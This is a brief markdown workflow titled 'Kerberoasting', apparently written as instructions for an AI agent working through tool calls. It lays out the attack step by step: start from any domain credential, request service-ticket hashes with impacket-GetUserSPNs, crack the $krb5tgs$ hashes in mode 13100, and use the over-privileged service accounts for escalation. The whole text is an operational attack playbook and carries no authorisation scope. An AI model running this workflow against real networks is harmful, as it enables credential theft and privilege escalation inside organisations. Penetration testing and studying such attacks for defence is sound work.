# Workflow — Kerberoasting

1. You need any valid domain credential first.
2. `run_command("impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc> -request")`
3. `$krb5tgs$` hashes -> `hash_crack` (mode auto-detected as 13100).
4. Service accounts are often over-privileged: a cracked one is a big step.
